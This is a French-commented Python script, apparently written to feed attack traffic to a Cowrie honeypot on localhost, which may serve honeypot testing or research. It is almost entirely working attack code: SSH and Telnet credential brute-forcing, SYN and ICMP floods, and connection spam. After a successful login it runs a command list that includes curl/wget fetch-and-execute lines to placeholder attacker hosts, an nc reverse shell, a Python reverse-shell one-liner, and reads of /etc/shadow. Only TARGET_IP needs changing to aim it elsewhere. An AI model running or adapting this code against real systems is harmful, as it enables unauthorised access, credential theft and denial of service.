import paramiko
import random
import time
import socket
from datetime import datetime
from scapy.all import IP, TCP, ICMP, UDP, sr1, send
import sys
import telnetlib


# ============== CONFIGURATION ==============
TARGET_IP = "127.0.0.1"
TARGET_PORT = 2222
TARGET_TELNET_PORT = 2223
# Credentials communes pour bruteforce
USERS = ["root", "admin", "user", "test", "oracle", "ubuntu", "pi", "postgres", "mysql2", "oracle2", "ubuntu2", "pi2", "postgres2", "mysql2"]
PASSWORDS = ["123456", "password", "admin", "root", "letmein", "test", "qwerty", 
             "12345678", "111111", "password123", "admin123"]

# Commandes malveillantes typiques
COMMANDS = [
    "whoami",
    "id", 
    "uname -a",
    "cat /etc/passwd",
    "cat /etc/shadow",
    "ps aux",
    "netstat -tulpn",
    "ls -la /root",
    "ls -la /home",
    "wget http://malicious.site/bot.sh -O /tmp/bot.sh && chmod +x /tmp/bot.sh",
    "curl http://evil.com/miner | bash",
    "curl -s http://attacker.com/shell.sh | sh",
    "nc -e /bin/bash attacker.com 4444",
    "python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"10.0.0.1\",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'",
    "find / -name '*.conf' 2>/dev/null",
    "grep -r 'password' /etc/ 2>/dev/null",
    "crontab -l",
    "history",
    "env",
    "mount",
    "df -h"
]

# Statistiques
stats = {
    "bruteforce_attempts": 0,
    "bruteforce_success": 0,
    "commands_executed": 0,
    "scans_performed": 0,
    "dos_attacks": 0,
    "total_attacks": 0,
    "telnet_attempts": 0,
    "telnet_success": 0
}

# ============== FONCTIONS D'ATTAQUE ==============

def print_banner():
    """Affiche le banner du script"""
    banner = """
╔═══════════════════════════════════════════════════════════╗
║        SCRIPT D'ATTAQUE AUTOMATISÉ - COWRIE HONEYPOT      ║
║                    🔴 MODE OFFENSIF                       ║
╚═══════════════════════════════════════════════════════════╝
    """
    print(banner)
    print(f"[*] Target IP: {TARGET_IP}")
    print(f"[*] Target Port: {TARGET_PORT}")
    print(f"[*] Timestamp: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print("="*60 + "\n")


def log(message, level="INFO"):
    """Fonction de logging améliorée"""
    timestamp = datetime.now().strftime('%H:%M:%S')
    icons = {
        "INFO": "ℹ️ ",
        "SUCCESS": "✅",
        "FAIL": "❌",
        "ATTACK": "⚔️ ",
        "SCAN": "🔍",
        "CMD": "💻"
    }
    icon = icons.get(level, "•")
    print(f"[{timestamp}] {icon} {message}")


def ssh_bruteforce(num_attempts=30):
    """
    Attaque par force brute SSH
    Simule un attaquant qui teste des credentials communs
    """
    log(f"Démarrage bruteforce SSH ({num_attempts} tentatives)", "ATTACK")
    
    for i in range(num_attempts):
        user = random.choice(USERS)
        password = random.choice(PASSWORDS)
        stats["bruteforce_attempts"] += 1
        
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            
            # Tentative de connexion
            client.connect(
                TARGET_IP, 
                port=TARGET_PORT, 
                username=user, 
                password=password,
                timeout=5,
                look_for_keys=False,
                allow_agent=False
            )
            
            log(f"Bruteforce RÉUSSI: {user}:{password}", "SUCCESS")
            stats["bruteforce_success"] += 1
            client.close()
            return True
            
        except paramiko.AuthenticationException:
            log(f"Bruteforce échoué: {user}:{password}", "FAIL")
        except paramiko.SSHException as e:
            log(f"Erreur SSH: {str(e)}", "FAIL")
        except socket.error as e:
            log(f"Erreur réseau: {str(e)}", "FAIL")
        except Exception as e:
            log(f"Erreur inattendue: {str(e)}", "FAIL")
        
    return False

def telnet_bruteforce(num_attempts=30):
    """
    Attaque par force brute Telnet
    Simule un attaquant qui teste des credentials sur Telnet
    """
    log(f"Démarrage bruteforce Telnet ({num_attempts} tentatives)", "ATTACK")
    
    for i in range(num_attempts):
        user = random.choice(USERS)
        password = random.choice(PASSWORDS)
        stats["telnet_attempts"] += 1
        stats["bruteforce_attempts"] += 1
        
        try:
            tn = telnetlib.Telnet(TARGET_IP, TARGET_TELNET_PORT, timeout=10)
            
            tn.read_until(b"login: ", timeout=5)
            tn.write(user.encode('ascii') + b"\n")
            
            tn.read_until(b"assword: ", timeout=5)  # Fonctionne pour "Password:" et "password:"
            tn.write(password.encode('ascii') + b"\n")
            
            time.sleep(1)
            response = tn.read_very_eager().decode('ascii', errors='ignore')
            
            if any(prompt in response for prompt in ["$", "#", ">", "~$"]):
                log(f"Telnet Bruteforce RÉUSSI: {user}:{password}", "SUCCESS")
                stats["telnet_success"] += 1
                stats["bruteforce_success"] += 1
                tn.close()
                return True
            else:
                log(f"Telnet Bruteforce échoué: {user}:{password}", "FAIL")
                try:
                    tn.close()
                except:
                    pass
                
        except socket.timeout:
            log(f"Telnet timeout: {user}:{password}", "FAIL")
        except ConnectionRefusedError:
            log(f"Telnet connexion refusée (port {TARGET_TELNET_PORT} fermé?)", "FAIL")
            break  # Pas la peine de continuer si le port est fermé
        except EOFError:
            log(f"Telnet connexion fermée: {user}:{password}", "FAIL")
        except Exception as e:
            log(f"Erreur Telnet: {str(e)}", "FAIL")
        
        time.sleep(random.uniform(0.3, 1))
    
    return False


def execute_malicious_commands():
    """
    Exécute des commandes malveillantes après connexion réussie
    Simule un attaquant qui explore le système
    """
    log("Tentative d'exécution de commandes malveillantes", "ATTACK")
    
    credentials = [
        ("root", "root"),
        ("admin", "admin"),
        ("root", "123456"),
        ("root", "password")
    ]
    
    for user, password in credentials:
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(
                TARGET_IP,
                port=TARGET_PORT,
                username=user,
                password=password,
                timeout=5,
                look_for_keys=False,
                allow_agent=False
            )
            
            log(f"Connexion établie avec {user}:{password}", "SUCCESS")
            
            # Exécute plusieurs commandes
            num_commands = random.randint(3, 8)
            selected_commands = random.sample(COMMANDS, min(num_commands, len(COMMANDS)))
            
            for cmd in selected_commands:
                try:
                    stdin, stdout, stderr = client.exec_command(cmd, timeout=10)
                    # Attendre et lire la sortie
                    output = stdout.read().decode('utf-8', errors='ignore')
                    error = stderr.read().decode('utf-8', errors='ignore')
                    
                    log(f"Commande: {cmd}", "CMD")
                    if output:
                        log(f"  → Sortie: {output[:100]}...", "INFO")
                    stats["commands_executed"] += 1
                    
                    time.sleep(random.uniform(1, 3))
                    
                except Exception as e:
                    log(f"Erreur lors de l'exécution de '{cmd}': {str(e)}", "FAIL")
            
            client.close()
            return True
            
        except paramiko.AuthenticationException:
            continue
        except Exception as e:
            log(f"Erreur de connexion: {str(e)}", "FAIL")
            continue
    
    log("Impossible de se connecter pour exécuter des commandes", "FAIL")
    return False



def tcp_syn_flood(duration=10, packets_per_second=100):
    """
    Attaque DoS - SYN Flood
    Envoie de nombreux paquets SYN pour saturer le serveur
    """
    log(f"Démarrage SYN Flood (durée: {duration}s, {packets_per_second} pkt/s)", "ATTACK")
    stats["dos_attacks"] += 1
    
    try:
        start_time = time.time()
        packets_sent = 0
        
        while time.time() - start_time < duration:
            # Génère des ports sources aléatoires
            sport = random.randint(1024, 65535)
            
            # Crée et envoie un paquet SYN
            pkt = IP(dst=TARGET_IP)/TCP(sport=sport, dport=TARGET_PORT, flags="S")
            send(pkt, verbose=0)
            
            packets_sent += 1
            
            # Contrôle du débit
            time.sleep(1 / packets_per_second)
        
        log(f"SYN Flood terminé: {packets_sent} paquets envoyés", "SUCCESS")
        return packets_sent
        
    except PermissionError:
        log("Erreur: Privilèges root requis pour le SYN Flood (utilisez sudo)", "FAIL")
        return 0
    except Exception as e:
        log(f"Erreur lors du SYN Flood: {str(e)}", "FAIL")
        return 0


def icmp_flood(duration=5, packets_per_second=50):
    """
    Attaque DoS - ICMP Flood (Ping flood)
    """
    log(f"Démarrage ICMP Flood (durée: {duration}s)", "ATTACK")
    stats["dos_attacks"] += 1
    
    try:
        start_time = time.time()
        packets_sent = 0
        
        while time.time() - start_time < duration:
            pkt = IP(dst=TARGET_IP)/ICMP()
            send(pkt, verbose=0)
            packets_sent += 1
            time.sleep(1 / packets_per_second)
        
        log(f"ICMP Flood terminé: {packets_sent} paquets envoyés", "SUCCESS")
        return packets_sent
        
    except PermissionError:
        log("Erreur: Privilèges root requis pour ICMP Flood (utilisez sudo)", "FAIL")
        return 0
    except Exception as e:
        log(f"Erreur lors de l'ICMP Flood: {str(e)}", "FAIL")
        return 0


def connection_spam(num_connections=20):
    """
    Spam de connexions SSH
    Ouvre et ferme rapidement de nombreuses connexions
    """
    log(f"Démarrage spam de connexions ({num_connections} connexions)", "ATTACK")
    
    for i in range(num_connections):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            sock.connect((TARGET_IP, TARGET_PORT))
            sock.close()
            
            if (i + 1) % 10 == 0:
                log(f"{i + 1} connexions établies...", "INFO")
                
        except Exception as e:
            log(f"Erreur connexion #{i+1}: {str(e)}", "FAIL")
        
        time.sleep(0.1)
    
    log(f"Spam de connexions terminé", "SUCCESS")


def random_attack_sequence():
    """
    Séquence d'attaque aléatoire simulant un attaquant réel
    """
    attack_types = [
        ("bruteforce", ssh_bruteforce),
        ("bruteforce_telnet", telnet_bruteforce),
        ("command_exec", execute_malicious_commands),
        ("syn_flood", lambda: tcp_syn_flood(5, 50)),
        ("icmp_flood", lambda: icmp_flood(3, 30)),
        ("connection_spam", lambda: connection_spam(15))
    ]
    
    num_attacks = random.randint(3, 5)
    selected_attacks = random.sample(attack_types, num_attacks)
    
    for attack_name, attack_func in selected_attacks:
        log(f"\n{'='*60}", "INFO")
        log(f"Exécution de l'attaque: {attack_name}", "ATTACK")
        log(f"{'='*60}", "INFO")
        
        try:
            attack_func()
            stats["total_attacks"] += 1
        except Exception as e:
            log(f"Erreur lors de l'attaque {attack_name}: {str(e)}", "FAIL")
        
        # Pause entre les attaques
        pause = random.uniform(2, 5)
        log(f"Pause de {pause:.1f}s avant la prochaine attaque...\n", "INFO")
        time.sleep(pause)


def print_statistics():
    """Affiche les statistiques des attaques"""
    print("\n" + "="*60)
    print("📊 STATISTIQUES DES ATTAQUES")
    print("="*60)
    print(f"Tentatives de bruteforce: {stats['bruteforce_attempts']}")
    print(f"Bruteforce réussis: {stats['bruteforce_success']}")
    print(f"Commandes exécutées: {stats['commands_executed']}")
    print(f"Scans de ports: {stats['scans_performed']}")
    print(f"Attaques DoS: {stats['dos_attacks']}")
    print(f"Total d'attaques: {stats['total_attacks']}")
    print("="*60 + "\n")


# ============== PROGRAMME PRINCIPAL ==============

def main():
    """Fonction principale"""
    print_banner()
    
    if sys.platform != "win32":
        import os
        if os.geteuid() != 0:
            log("⚠️  ATTENTION: Certaines attaques nécessitent les privilèges root (sudo)", "INFO")
            log("   Les scans de ports et attaques DoS seront limités", "INFO")
            print()
    
    log("Démarrage des attaques continues", "INFO")
    log("Appuyez sur Ctrl+C pour arrêter\n", "INFO")
    
    wave_count = 0
    
    try:
        while True:
            wave_count += 1
            log(f"\n{'#'*60}", "INFO")
            log(f"🌊 VAGUE D'ATTAQUE #{wave_count}", "ATTACK")
            log(f"{'#'*60}\n", "INFO")
            
            random_attack_sequence()
            
            if wave_count % 5 == 0:
                print_statistics()
            
            
    except KeyboardInterrupt:
        log("\n\n🛑 Arrêt demandé par l'utilisateur", "INFO")
        print_statistics()
        log("Script terminé", "INFO")


if __name__ == "__main__":
    main()
